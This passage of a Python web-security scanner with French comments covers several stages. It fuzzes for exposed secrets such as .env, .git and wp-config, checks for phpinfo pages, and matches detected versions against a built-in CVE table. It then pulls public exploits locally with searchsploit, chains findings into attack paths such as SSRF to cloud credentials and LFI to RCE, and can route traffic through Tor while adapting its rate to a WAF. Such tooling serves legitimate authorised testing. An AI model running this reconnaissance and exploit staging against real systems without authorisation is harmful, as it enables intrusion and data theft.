             (f" | {eff_rate} req/s max" if eff_rate else " | illimité"))
    log_info(f"Extensions: {', '.join(repr(e) for e in extensions[:10])}")

    http.calibrate_404(state.base_url)
    http._bulk_mode = True   # Supprime le verbose HTTP pendant le fuzz

    # Le rate limit WAF-adaptatif est délégué au rate limiter global de SmartHTTP
    if eff_rate:
        http.set_rate(eff_rate)

    findings = []
    tested = 0
    start = time.time()

    # Try async fuzzer first (5-20x faster)
    if HAS_AIOHTTP and not tor.enabled:
        log_info(f"Utilisation du fuzzer async (aiohttp) — max perf")
        async_results = mod_fuzz_async(state, http, tor, targets, threads, eff_rate)
        if async_results is not None:
            findings = async_results
            # Jump to alerting
            crit_kw = [".env",".git","admin","backup","config","secret","debug",
                       "phpinfo","info.php","actuator","swagger","credentials","dump",
                       "database",".sql","wp-config","heapdump","setup","install"]
            for item in findings:
                if any(kw in item["path"].lower() for kw in crit_kw):
                    state.add(Finding("HAUT","dir",f"Path sensible: {item['path']}",
                        f"HTTP {item['status']} | {item['size']}B",
                        url=f"{state.base_url}{item['path']}"))
            _check_phpinfo_content(state, http, findings)
            out = os.path.join(state.output_dir, "fuzz.json")
            with open(out,"w") as f_out: json.dump(findings, f_out, indent=2)
            log_ok(f"Résultats → {out}")
            return findings
        log_warn("Async fuzzer fallback → ThreadPool")

    # Sync ThreadPool fallback

    def _fuzz(path):
        r = http.get(f"{state.base_url}/{path.lstrip('/')}", timeout=6, retries=0)
        if r and http.is_real(r):
            ct = r.get("headers",{}).get("Content-Type","").split(";")[0]
            redir = r["headers"].get("Location","") if r["status"] in (301,302,307,308) else ""
            return {"path":f"/{path.lstrip('/')}","status":r["status"],
                    "size":r["size"],"ct":ct.strip(),"redir":redir}
        return None

    with ThreadPoolExecutor(max_workers=threads) as pool:
        futs = {pool.submit(_fuzz, path): path for path in targets}

        for f in as_completed(futs):
            tested += 1
            if tested % 100 == 0:
                el = time.time()-start
                _console_print(f"\r  {X.DIM}[{tested}/{len(targets)}] {tested/el:.0f}/s | "
                      f"{len(findings)} trouvé(s){X.W}", end="", flush=True)
            r = f.result()
            if r:
                findings.append(r)
                s = r["status"]
                sc = X.G if s==200 else X.CY if s in (301,302,307,308) else X.Y
                rd = f" → {r['redir'][:50]}" if r["redir"] else ""
                _console_print(f"\r  {sc}[{s}]{X.W} {r['path']:<45} {r['size']:>8}B{rd}")

    elapsed = time.time()-start
    _console_print(f"\n\n  {X.BD}Terminé: {tested} reqs en {elapsed:.1f}s ({tested/elapsed:.0f}/s){X.W}")

    # Alertes basées sur le chemin
    crit_kw = [".env",".git","admin","backup","config","secret","debug",
               "phpinfo","info.php","actuator","swagger","credentials","dump",
               "database",".sql","wp-config","heapdump","setup","install"]
    for item in findings:
        if any(kw in item["path"].lower() for kw in crit_kw):
            state.add(Finding("HAUT","dir",f"Path sensible: {item['path']}",
                f"HTTP {item['status']} | {item['size']}B",
                url=f"{state.base_url}{item['path']}"))

    # Vérification du contenu pour les fichiers PHP d'information
    _check_phpinfo_content(state, http, findings)

    http._bulk_mode = False
    # Sauvegarder
    out = os.path.join(state.output_dir, "fuzz.json")
    with open(out,"w") as f: json.dump(findings, f, indent=2)
    log_ok(f"Résultats → {out}")
    return findings


def _check_phpinfo_content(state, http, fuzz_findings):
    """Vérifie si des fichiers .php trouvés par le fuzzer exposent phpinfo()."""
    php_paths = [f["path"] for f in fuzz_findings
                 if f.get("status") == 200 and f["path"].endswith(".php")
                 and f.get("size", 0) > 10]
    for path in php_paths[:10]:
        r = http.get(f"{state.base_url}{path}", timeout=8, retries=0)
        if not r: continue
        body = r.get("body","")
        if "php version" in body.lower() and "phpinfo" in body.lower():
            state.add(Finding("CRITIQUE","file",
                f"phpinfo() exposé: {path}",
                "Expose: version PHP, chemins serveur, variables d'env, extensions",
                f'curl -s "{state.base_url}{path}" | grep -iE "PHP Version|DOCUMENT_ROOT|SERVER_ADDR"',
                url=f"{state.base_url}{path}",
                remediation="Supprimer ce fichier du serveur de production"))


# ── ASYNC FUZZER (aiohttp) — ~5-20x plus rapide que ThreadPool ──

def mod_fuzz_async(state, http, tor, targets, threads, eff_rate):
    """Async fuzzer using aiohttp. Called from mod_fuzz when aiohttp is available.

    aiohttp ne passe plus par un proxy applicatif (cf. TorManager) : le routage Tor, quand actif,
    est assuré de façon transparente au niveau OS par proxychains, qui encadre tout le process —
    aiohttp y est donc aussi bien soumis que requests/urllib. Plus besoin de retomber sur le
    fuzzer synchrone quand Tor est actif."""
    if not HAS_AIOHTTP:
        return None  # Fallback to sync

    findings = []
    tested = [0]
    start = time.time()
    sem = asyncio.Semaphore(threads)

    async def _fuzz_one(session, path):
        async with sem:
            if eff_rate:
                await asyncio.sleep(1.0 / eff_rate)
            url = f"{state.base_url}/{path.lstrip('/')}"
            try:
                async with session.get(url, timeout=aiohttp.ClientTimeout(total=6),
                                        ssl=False) as resp:
                    body = await resp.text(errors="replace")
                    result = {"status": resp.status, "body": body,
                              "size": len(body), "headers": dict(resp.headers)}
                    tested[0] += 1

                    if not http.is_real(result):
                        return None

                    ct = resp.headers.get("Content-Type", "").split(";")[0]
                    redir = resp.headers.get("Location", "") if resp.status in (301,302,307,308) else ""
                    return {"path": f"/{path.lstrip('/')}", "status": resp.status,
                            "size": len(body), "ct": ct.strip(), "redir": redir}
            except Exception:
                tested[0] += 1
                return None

    async def _run_all():
        connector = aiohttp.TCPConnector(limit=threads, ttl_dns_cache=300,
                                          enable_cleanup_closed=True)
        headers = {"User-Agent": http.ua,
                   "Accept": "text/html,application/xhtml+xml,*/*;q=0.8"}
        async with aiohttp.ClientSession(connector=connector, headers=headers) as session:
            tasks = [_fuzz_one(session, path) for path in targets]
            for coro in asyncio.as_completed(tasks):
                r = await coro
                if r:
                    findings.append(r)
                    s = r["status"]
                    sc = X.G if s==200 else X.CY if s in (301,302,307,308) else X.Y
                    rd = f" → {r['redir'][:50]}" if r["redir"] else ""
                    _console_print(f"\r  {sc}[{s}]{X.W} {r['path']:<45} {r['size']:>8}B{rd}")
                if tested[0] % 200 == 0:
                    el = time.time() - start
                    _console_print(f"\r  {X.DIM}[{tested[0]}/{len(targets)}] "
                          f"{tested[0]/el:.0f}/s | {len(findings)} trouvé(s){X.W}",
                          end="", flush=True)

    try:
        loop = asyncio.new_event_loop()
        loop.run_until_complete(_run_all())
        loop.close()
    except Exception as e:
        log_warn(f"Async fuzzer error: {e}, fallback sync")
        return None

    elapsed = time.time() - start
    _console_print(f"\n\n  {X.BD}[ASYNC] Terminé: {tested[0]} reqs en {elapsed:.1f}s ({tested[0]/elapsed:.0f}/s){X.W}")
    return findings



# ══════════════════════════════════════════════════════════════════
# MODULE 7 — CVE MATCHING (base étendue + comparaison de version)
# ══════════════════════════════════════════════════════════════════

def _ver_tuple(v):
    try: return tuple(int(x) for x in re.findall(r'\d+', v)[:4])
    except Exception: return (0,)

def _ver_in_range(detected, min_ver, max_ver):
    """Vérifie que min_ver <= detected <= max_ver.
    min_ver="0.0" signifie "toutes les versions anciennes".
    """
    d = _ver_tuple(detected)
    return _ver_tuple(min_ver) <= d <= _ver_tuple(max_ver)

def _ver_lte(detected, max_affected):
    return _ver_tuple(detected) <= _ver_tuple(max_affected)

# (min_version, max_version_affected, cve, cvss, description)
# min_version = "0.0" → toutes les versions jusqu'à max
# min_version précise → vulnérabilité INTRODUITE dans cette version (pas présente avant)
CVE_DB = {
    "Apache": [
        # CVE-2021-41773 : introduit dans 2.4.49 (normalisation du chemin réécrite)
        # → PAS de faux-positif sur 2.4.37, 2.4.46, etc.
        ("2.4.49","2.4.49","CVE-2021-41773","9.8","Path traversal + RCE mod_cgi"),
        ("2.4.50","2.4.50","CVE-2021-42013","9.8","Bypass du fix CVE-2021-41773"),
        ("0.0","2.4.29","CVE-2017-15715","8.1","Upload bypass via newline dans filename"),
        ("0.0","2.4.25","CVE-2017-9788","9.1","Use-after-free mod_auth_digest"),
        ("0.0","2.4.25","CVE-2017-7679","9.8","Buffer overread mod_mime"),
        ("0.0","2.4.25","CVE-2017-3167","9.8","Auth bypass ap_get_basic_auth_pw()"),
        ("0.0","2.4.23","CVE-2016-8743","7.5","HTTP Request Smuggling"),
        ("0.0","2.4.23","CVE-2016-0736","9.8","Padding oracle mod_session_crypto"),
        ("0.0","2.4.10","CVE-2014-0226","6.8","Race condition mod_status"),
    ],
    "Nginx": [
        ("0.0","1.20.0","CVE-2021-23017","7.7","DNS resolver off-by-one (UDP)"),
        ("0.0","1.17.2","CVE-2019-9511","7.5","HTTP/2 DoS Data Dribble"),
    ],
    "PHP": [
        # CVE-2024-4577 : introduit dans PHP 8.x, Windows uniquement
        ("8.0.0","8.3.7","CVE-2024-4577","9.8","CGI argument injection RCE (Windows+CJK)"),
        ("0.0","7.4.21","CVE-2019-11043","9.8","PHP-FPM underflow RCE"),
        ("0.0","7.2.0","CVE-2018-19518","9.8","imap_open() RCE"),
        ("0.0","7.0.99","CVE-2016-5385","8.1","HTTPoxy injection header Proxy"),
        ("0.0","5.6.99","CVE-2015-6835","9.8","Use-after-free unserialize()"),
        ("0.0","5.6.8","CVE-2015-2348","5.0","Null byte injection filenames"),
        ("0.0","5.5.99","CVE-2015-4602","9.8","Type confusion __toString()"),
        ("0.0","5.5.99","CVE-2015-0273","7.5","Use-after-free DateTimeZone"),
        ("0.0","5.4.99","CVE-2014-3670","6.8","Heap corruption exif"),
    ],
    "WordPress": [
        ("0.0","6.3.1","CVE-2023-2745","5.4","Directory traversal wp_lang"),
        ("0.0","6.0.99","CVE-2022-21661","7.5","SQL injection WP_Query"),
    ],
    "jQuery": [
        ("0.0","3.4.99","CVE-2020-11022","6.1","XSS via html()"),
    ],
    "Spring": [
        ("5.3.0","99.99","CVE-2022-22965","9.8","Spring4Shell RCE ClassLoader"),
    ],
    "ProFTPD": [
        ("1.3.5","1.3.5","CVE-2015-3306","10.0","mod_copy unauthenticated arbitrary file copy (RCE)"),
        ("1.3.5","1.3.6","CVE-2019-12815","9.8","mod_copy without authentication check (bypass)"),
    ],
    "OpenSSH": [
        ("0.0","7.2","CVE-2016-6515","7.8","Infinite loop / DoS via keyboard-interactive auth"),
        ("0.0","7.6","CVE-2018-15473","5.3","Username enumeration via timing side-channel"),
        ("0.0","7.6","CVE-2018-20685","5.9","scp client path traversal (malicious server → client write)"),
    ],
}

# ── Références documentation (OWASP/CWE) par type de vuln ────────────────────
VULN_REFS = {
    "phpinfo":         {"owasp":"https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/01-Information_Gathering/02-Fingerprint_Web_Server","cwe":"https://cwe.mitre.org/data/definitions/200.html"},
    "cookie":          {"owasp":"https://owasp.org/www-community/HttpOnly","cwe":"https://cwe.mitre.org/data/definitions/614.html"},
    "header_missing":  {"owasp":"https://owasp.org/www-project-secure-headers/","cwe":"https://cwe.mitre.org/data/definitions/693.html"},
    "info_leak_header":{"owasp":"https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/01-Information_Gathering/02-Fingerprint_Web_Server","cwe":"https://cwe.mitre.org/data/definitions/200.html"},
    "git_exposed":     {"owasp":"https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/02-Configuration_and_Deployment_Management_Testing/","cwe":"https://cwe.mitre.org/data/definitions/552.html"},
    "env_exposed":     {"owasp":"https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/02-Configuration_and_Deployment_Management_Testing/","cwe":"https://cwe.mitre.org/data/definitions/312.html"},
    "admin_panel":     {"owasp":"https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/04-Authentication_Testing/02-Testing_for_Default_Credentials","cwe":"https://cwe.mitre.org/data/definitions/521.html"},
    "cors":            {"owasp":"https://owasp.org/www-community/attacks/CORS_OriginHeaderScrutiny","cwe":"https://cwe.mitre.org/data/definitions/942.html"},
    "open_redirect":   {"owasp":"https://cheatsheetseries.owasp.org/cheatsheets/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html","cwe":"https://cwe.mitre.org/data/definitions/601.html"},
    "ssti":            {"owasp":"https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/18-Testing_for_Server-side_Template_Injection","cwe":"https://cwe.mitre.org/data/definitions/94.html"},
    "error_leak":      {"owasp":"https://owasp.org/www-community/Improper_Error_Handling","cwe":"https://cwe.mitre.org/data/definitions/209.html"},
    "actuator":        {"owasp":"https://cheatsheetseries.owasp.org/cheatsheets/Bean_Validation_Cheat_Sheet.html","cwe":"https://cwe.mitre.org/data/definitions/215.html"},
    "takeover":        {"owasp":"https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/02-Configuration_and_Deployment_Management_Testing/10-Test_for_Subdomain_Takeover","cwe":"https://cwe.mitre.org/data/definitions/840.html"},
    "generic_file":    {"owasp":"https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/02-Configuration_and_Deployment_Management_Testing/","cwe":"https://cwe.mitre.org/data/definitions/552.html"},
    "jwt":             {"owasp":"https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html","cwe":"https://cwe.mitre.org/data/definitions/327.html"},
    "blind_sqli":      {"owasp":"https://owasp.org/www-community/attacks/Blind_SQL_Injection","cwe":"https://cwe.mitre.org/data/definitions/89.html"},
    "sqli":            {"owasp":"https://owasp.org/www-community/attacks/SQL_Injection","cwe":"https://cwe.mitre.org/data/definitions/89.html"},
    "ssrf":            {"owasp":"https://owasp.org/www-community/attacks/Server_Side_Request_Forgery","cwe":"https://cwe.mitre.org/data/definitions/918.html"},
    "crlf":            {"owasp":"https://owasp.org/www-community/vulnerabilities/CRLF_Injection","cwe":"https://cwe.mitre.org/data/definitions/93.html"},
    "hpp":             {"owasp":"https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/04-Testing_for_HTTP_Parameter_Pollution","cwe":"https://cwe.mitre.org/data/definitions/235.html"},
    "host_header":     {"owasp":"https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/17-Testing_for_Host_Header_Injection","cwe":"https://cwe.mitre.org/data/definitions/20.html"},
    "wayback":         {"owasp":"https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/02-Configuration_and_Deployment_Management_Testing/","cwe":"https://cwe.mitre.org/data/definitions/1059.html"},
    "csrf":            {"owasp":"https://owasp.org/www-community/attacks/csrf","cwe":"https://cwe.mitre.org/data/definitions/352.html"},
    "dirlist":         {"owasp":"https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/02-Configuration_and_Deployment_Management_Testing/04-Review_Old_Backup_and_Unreferenced_Files_for_Sensitive_Information","cwe":"https://cwe.mitre.org/data/definitions/548.html"},
    "xxe":             {"owasp":"https://owasp.org/www-community/vulnerabilities/XML_External_Entity_(XXE)_Processing","cwe":"https://cwe.mitre.org/data/definitions/611.html"},
    "lfi":             {"owasp":"https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/11.1-Testing_for_Local_File_Inclusion","cwe":"https://cwe.mitre.org/data/definitions/22.html"},
    "cmdi":            {"owasp":"https://owasp.org/www-community/attacks/Command_Injection","cwe":"https://cwe.mitre.org/data/definitions/78.html"},
    "smuggling":       {"owasp":"https://portswigger.net/web-security/request-smuggling","cwe":"https://cwe.mitre.org/data/definitions/444.html"},
    "graphql":         {"owasp":"https://cheatsheetseries.owasp.org/cheatsheets/GraphQL_Cheat_Sheet.html","cwe":"https://cwe.mitre.org/data/definitions/200.html"},
    "websocket":       {"owasp":"https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/10-Testing_WebSockets","cwe":"https://cwe.mitre.org/data/definitions/345.html"},
    "prototype":       {"owasp":"https://owasp.org/www-community/vulnerabilities/Prototype_Pollution","cwe":"https://cwe.mitre.org/data/definitions/1321.html"},
    "sql_dump":        {"owasp":"https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/02-Configuration_and_Deployment_Management_Testing/","cwe":"https://cwe.mitre.org/data/definitions/312.html"},
}


def _get_refs(finding):
    """Retourne les références de documentation (OWASP/CWE/NVD) pour un finding."""
    ftype = _classify_finding(finding)
    refs = VULN_REFS.get(ftype) or VULN_REFS.get(finding.category) or {}
    # Pour les CVE, ajouter le lien NVD direct
    cve_m = re.search(r"CVE-\d{4}-\d+", finding.title)
    if cve_m:
        refs = dict(refs)
        refs["nvd"] = f"https://nvd.nist.gov/vuln/detail/{cve_m.group(0)}"
    return refs


def _fetch_exploits(state):
    """Recherche locale (searchsploit) d'exploits publics réels pour les CVE et technos
    détectées. Sauvegarde les résultats dans state.output_dir/exploits/."""
    if not shutil.which("searchsploit"):
        log_warn("searchsploit absent — installer le paquet exploitdb pour cette recherche")
        return 0

    log_section("EXPLOITS — Recherche locale (searchsploit)")
    exploits_dir = os.path.join(state.output_dir, "exploits")
    os.makedirs(exploits_dir, exist_ok=True)

    high_findings = [f for f in state.findings if f.severity in ("CRITIQUE","HAUT")]
    if not high_findings:
        log_ok("Aucun finding CRITIQUE/HAUT — skip recherche d'exploits")
        return 0

    downloaded = []

    # ── 1. CVE findings ────────────────────────────────────────────────
    cve_ids = []
    for fi in state.findings:
        m = re.search(r"CVE-\d{4}-\d+", fi.title)
        if m and m.group(0) not in cve_ids:
            cve_ids.append(m.group(0))

    for cve_id in cve_ids:
        log_info(f"searchsploit {cve_id}")
        try:
            r = subprocess.run(["searchsploit", "--json", cve_id],
                               capture_output=True, text=True, timeout=15)
            data = json.loads(r.stdout) if r.returncode == 0 else {}
            results = data.get("RESULTS_EXPLOIT", [])
            for ex in results[:3]:
                eid = str(ex.get("EDB-ID","")).strip()
                title = ex.get("Title","")[:70]
                if eid:
                    log_ok(f"  EDB-{eid}: {title}")
                    subprocess.run(["searchsploit", "-m", eid, "--dest", exploits_dir],
                                   capture_output=True, timeout=10)
                    downloaded.append(f"EDB-{eid} ({cve_id})")
        except Exception as e:
            log_warn(f"searchsploit {cve_id}: {e}")

    # ── 2. Technos détectées → searchsploit ───────────────────────────
    checked_techs = set()
    for tech in state.technologies:
        if not tech.version or tech.name in checked_techs: continue
        checked_techs.add(tech.name)
        major = tech.version.split(".")[0]
        query = f"{tech.name} {major}"
        log_info(f"searchsploit techno: {query}")
        try:
            r = subprocess.run(["searchsploit", "--json", query],
                               capture_output=True, text=True, timeout=15)
            data = json.loads(r.stdout) if r.returncode == 0 else {}
            results = data.get("RESULTS_EXPLOIT", [])
            if results:
                dest = os.path.join(exploits_dir,
                    f"searchsploit_{tech.name.replace('/','_')}_{tech.version}.txt")
                with open(dest, "w") as f:
                    for ex in results[:15]:
                        f.write(f"EDB-{ex.get('EDB-ID','?')}: {ex.get('Title','')}\n")
                        f.write(f"  {ex.get('Path','')}\n\n")
                log_ok(f"  {len(results)} résultat(s) → {dest}")
                downloaded.append(f"searchsploit {tech.name} {tech.version}: {len(results)} hits")
        except Exception as e:
            log_warn(f"searchsploit techno {query}: {e}")

    log_ok(f"Exploits: {len(downloaded)} trouvé(s)")
    log_ok(f"Dossier: {exploits_dir}/")
    return len(downloaded)


def _classify_finding(f):
    t = f.title.lower()
    if "phpinfo" in t: return "phpinfo"
    if "cookie" in t: return "cookie"
    if ".git" in t: return "git_exposed"
    if ".env" in t: return "env_exposed"
    if "admin" in t and f.category in ("file","dir"): return "admin_panel"
    if ".sql" in t or "dump" in t: return "sql_dump"
    if "cors" in t: return "cors"
    if "redirect" in t: return "open_redirect"
    if "ssti" in t: return "ssti"
    if "jwt" in t or f.category == "jwt": return "jwt"
    if "blind sqli" in t: return "blind_sqli"
    if f.category == "sqli" or "sqli error" in t or "sql injection" in t: return "sqli"
    if "ssrf" in t: return "ssrf"
    if "crlf" in t: return "crlf"
    if "parameter pollution" in t or "hpp" in t: return "hpp"
    if "host header" in t: return "host_header"
    if f.category == "csrf": return "csrf"
    if f.category == "dirlist" or "directory listing" in t: return "dirlist"
    if f.category == "xxe" or "xxe" in t: return "xxe"
    if f.category == "lfi" or "lfi" in t or "path traversal" in t: return "lfi"
    if f.category == "cmdi" or "command injection" in t: return "cmdi"
    if f.category == "smuggling" or "smuggl" in t: return "smuggling"
    if f.category == "graphql" or "graphql" in t: return "graphql"
    if f.category == "websocket" or "websocket" in t: return "websocket"
    if f.category == "prototype" or "prototype pollution" in t: return "prototype"
    if f.category == "wayback": return "wayback"
    if any(k in t for k in ("stack trace","erreur sql","debug","traceback","chemin serveur")): return "error_leak"
    if "actuator" in t: return "actuator"
    if "takeover" in t: return "takeover"
    if "manquant" in t: return "header_missing"
    if "info leak" in t or "x-powered" in t or "server=" in t: return "info_leak_header"
    if f.category == "file": return "generic_file"
    return None


def mod_cve(state, http, tor, nvd_live=False):
    log_section("MODULE 7 — CVE Matching par Version")
    found = 0
    for tech in state.technologies:
        if not tech.version: continue
        for db_name, entries in CVE_DB.items():
            if db_name.lower() not in tech.name.lower(): continue
            for min_ver, max_ver, cve_id, cvss, desc in entries:
                if _ver_in_range(tech.version, min_ver, max_ver):
                    found += 1
                    sev = "CRITIQUE" if float(cvss)>=9.0 else "HAUT" if float(cvss)>=7.0 else "MOYEN"
                    state.add(Finding(sev,"cve",
                        f"{cve_id} (CVSS {cvss}): {tech.name} {tech.version}",
                        desc, f"Version détectée {tech.version} dans l'intervalle vulnérable {min_ver}-{max_ver}",
                        url=state.base_url,
                        remediation=f"Mettre à jour {db_name}",
                        cvss=float(cvss)))

    # NVD Live lookup
    if nvd_live:
        log_sub("NVD Live Lookup (api.nvd.nist.gov)")
        checked = set()
        for tech in state.technologies:
            if not tech.version or tech.name in checked: continue
            checked.add(tech.name)
            log_info(f"Recherche NVD: {tech.name} {tech.version}...")
            nvd_results = _nvd_lookup(tech.name, tech.version)
            for cve_id, cvss, desc in nvd_results:
                # Éviter les doublons
                if any(cve_id in f.title for f in state.findings): continue
                found += 1
                sev = "CRITIQUE" if cvss>=9.0 else "HAUT" if cvss>=7.0 else "MOYEN"
                state.add(Finding(sev,"cve",
                    f"{cve_id} (CVSS {cvss}): {tech.name} {tech.version} [NVD]",
                    desc[:120],
                    f"https://nvd.nist.gov/vuln/detail/{cve_id}",
                    url=state.base_url,
                    remediation=f"Mettre à jour {tech.name}",
                    cvss=cvss))
            time.sleep(1)  # NVD rate limit

    if not found: log_ok("Aucun CVE connu")
    else: log_warn(f"{found} CVE potentiel(s)")
    log_info("Scan complet: nuclei -u <target> -t cves/")


# ══════════════════════════════════════════════════════════════════
# MODULE 8 — CHAÎNAGE
# ══════════════════════════════════════════════════════════════════
def mod_chain(state, http, tor):
    log_section("MODULE 8 — Chaînage de Vulnérabilités")
    chains = []
    cats = defaultdict(list)
    for f in state.findings: cats[f.category].append(f)

    has = lambda kw: any(kw in f.title.lower() or kw in f.category for f in state.findings)

    if cats["cors"] and cats["secret"]:
        chains.append(("CRITIQUE","CORS + Secret JS → Vol de données",
            ["Secret trouvé dans le JS","CORS permissif","Exfiltration cross-origin"],"Compromission comptes"))
    if has(".git"):
        chains.append(("CRITIQUE",".git exposé → Code source + secrets",
            [".git accessible","git-dumper reconstruit le code","Secrets dans l'historique"],"Compromission complète"))
    if has(".env"):
        chains.append(("CRITIQUE",".env exposé → Accès BDD/services",
            [".env avec credentials","Connexion directe BDD/cloud","Exfiltration"],"Compromission infrastructure"))
    if (has("phpinfo") or has("debug") or has("stack trace")) and cats.get("cve"):
        chains.append(("CRITIQUE","Info Disclosure + CVE → RCE",
            ["Versions exposées via debug/phpinfo","CVEs connues matchées","Exploits publics disponibles"],"RCE"))
    if has("cookie") and (cats.get("cors") or has("xss")):
        chains.append(("HAUT","Cookie non sécurisé → Session Hijack",
            ["Cookie sans HttpOnly","XSS ou CORS permissif","Vol de session"],"Account takeover"))
    if has("redirect") and (has("oauth") or state.has_api):
        chains.append(("HAUT","Open Redirect + OAuth → Account Takeover",
            ["Open redirect trouvé","Callback OAuth redirigé","Token intercepté"],"Account takeover"))
    if has("ssti"):
        chains.append(("CRITIQUE","SSTI → RCE directe",
            ["Template injection confirmée","Escalade commande système","Serveur compromis"],"RCE"))
    if has("takeover"):
        chains.append(("HAUT","Subdomain Takeover → Phishing",
            ["CNAME dangling","Ressource réclamable","Phishing sur domaine légitime"],"Vol credentials"))
    if has("ssrf"):
        chains.append(("CRITIQUE","SSRF → Cloud Metadata → Compromission infra",
            ["SSRF confirmé","Accès metadata cloud (AWS/GCP/Azure)","Vol de credentials IAM","Pivot vers les services internes"],"Compromission infrastructure cloud"))
    if has("blind sqli"):
        chains.append(("CRITIQUE","Blind SQLi → Extraction BDD complète",
            ["Blind SQLi timing confirmé","sqlmap en mode automatique","Dump users/passwords/données"],"Fuite de données totale"))
    if has("jwt") and has("alg"):
        chains.append(("HAUT","JWT forgé → Élévation de privilèges",
            ["JWT avec algorithme faible (none/HS256)","Token forgé avec rôle admin","Accès aux fonctionnalités admin"],"Élévation de privilèges"))
    if has("crlf"):
        chains.append(("HAUT","CRLF → XSS / Session Fixation",
            ["CRLF injection dans les headers","Injection Set-Cookie ou Content-Type","XSS via header injection ou cache poisoning"],"XSS / Session hijacking"))
    if has("host header"):
        chains.append(("HAUT","Host Header → Password Reset Poisoning",
            ["Host header reflété dans la réponse","Lien de reset password utilise le Host","Attaquant reçoit le token de reset"],"Account takeover via reset password"))
    if cats.get("csrf") and (has("xss") or has("cookie")):
        chains.append(("HAUT","CSRF + XSS/Cookie → Actions non autorisées",
            ["Formulaire sans token CSRF","XSS ou cookie non sécurisé pour delivery","Actions critiques forcées (changement password, transfert)"],"Account takeover / modification données"))
    if cats.get("dirlist") and (cats.get("file") or cats.get("secret")):
        chains.append(("HAUT","Directory Listing + Fichiers sensibles → Fuite de données",
            ["Directory listing activé","Fichiers sensibles découverts dans les répertoires","Téléchargement massif de données (wget -r)"],"Exfiltration code source / données"))
    if cats.get("xxe"):
        chains.append(("CRITIQUE","XXE → Lecture fichiers + SSRF interne",
            ["Parseur XML accepte les DTD/entités externes","Lecture de /etc/passwd, configs, clés","SSRF interne via protocole HTTP/FTP","Exfiltration OOB via DNS/HTTP"],"Compromission serveur complète"))
    if cats.get("xxe") and has("ssrf"):
        chains.append(("CRITIQUE","XXE + SSRF → Pivot réseau interne",
            ["XXE avec entité SYSTEM","SSRF confirmé","Scan des services internes via XXE","Accès metadata cloud (169.254.169.254)"],"Compromission infrastructure"))
    if cats.get("lfi"):
        chains.append(("CRITIQUE","LFI → Lecture configs + RCE (log poisoning)",
            ["LFI confirmée sur un paramètre","Lecture /etc/passwd, configs, .env","Log poisoning ou PHP wrappers → RCE"],"Compromission serveur"))
    if cats.get("cmdi"):
        chains.append(("CRITIQUE","Command Injection → Contrôle total serveur",
            ["Injection OS confirmée","Reverse shell possible","Accès système complet"],"RCE + pivot réseau"))
    if cats.get("sqli") or (has("sqli") and not has("blind")):
        chains.append(("CRITIQUE","SQLi Error-Based → Dump BDD complet",
            ["Erreur SQL exposée","UNION-based extraction possible","Dump users/passwords/données"],"Fuite de données totale"))
    if cats.get("smuggling"):
        chains.append(("HAUT","HTTP Smuggling → Cache Poisoning + Request Hijacking",
            ["Désynchronisation CL/TE détectée","Requêtes injectées dans le pipeline","Cache poisoning ou vol de session"],"Compromission multi-utilisateurs"))
    if cats.get("graphql") and (has("introspection") or has("batching")):
        chains.append(("HAUT","GraphQL Introspection + Batching → Enum + Bruteforce",
            ["Schéma complet exposé via introspection","Mutations sensibles découvertes","Batching pour bruteforce auth"],"Fuite de données + account takeover"))
    if cats.get("websocket") and (has("cookie") or has("cors")):
        chains.append(("HAUT","WebSocket Hijacking + Cookie/CORS → Vol de données temps réel",
            ["WebSocket accepte Origin malveillante","Cookies envoyés automatiquement","Données live interceptées par l'attaquant"],"Espionnage temps réel"))
    if cats.get("prototype") and has("xss"):
        chains.append(("HAUT","Prototype Pollution + XSS → Client-side RCE",
            ["Prototype pollution dans le JS","Injection de propriétés malveillantes","XSS déclenché via prototype modifié"],"Compromission navigateur utilisateur"))
    if cats.get("lfi") and cats.get("cmdi"):
        chains.append(("CRITIQUE","LFI + CMDi → Compromission complète",
            ["LFI pour lire les configs/sources","CMDi pour exécuter des commandes","Combinaison = contrôle total du serveur"],"Compromission totale"))

    for sev, name, steps, impact in chains:
        log_crit(f"CHAÎNE: {name}")
        for s in steps: _console_print(f"       {X.DIM}→ {s}{X.W}")
        _console_print(f"       {X.R}Impact: {impact}{X.W}")
        state.add(Finding(sev,"chain",name," → ".join(steps),remediation=f"Impact: {impact}"))
    if not chains: log_ok("Aucune chaîne identifiée")


# ══════════════════════════════════════════════════════════════════
# RAPPORT FINAL — CURL + CVE + EXPLOITS INTÉGRÉS
# ══════════════════════════════════════════════════════════════════
def generate_report(state, http=None):
    log_section("RAPPORT FINAL")
    stats = state.stats()
    risk = state.risk_score()
    risk_label = "CRITIQUE" if risk>=60 else "ÉLEVÉ" if risk>=40 else "MODÉRÉ" if risk>=20 else "FAIBLE"
    now = datetime.now(timezone.utc).strftime('%Y-%m-%d %H:%M UTC')

    _console_print(f"""
  {X.BD}Cible{X.W}         : {state.base_url}
  {X.BD}Stack{X.W}         : {_stack_str(state)}
  {X.BD}WAF{X.W}           : {state.waf_detected or 'Non'} ({state.waf_aggressiveness}/10)
  {X.BD}Risque{X.W}        : {X.R if risk>=60 else X.Y if risk>=30 else X.G}{X.BD}{risk}/100 ({risk_label}){X.W}
  {X.BD}Findings{X.W}      : {len(state.findings)}
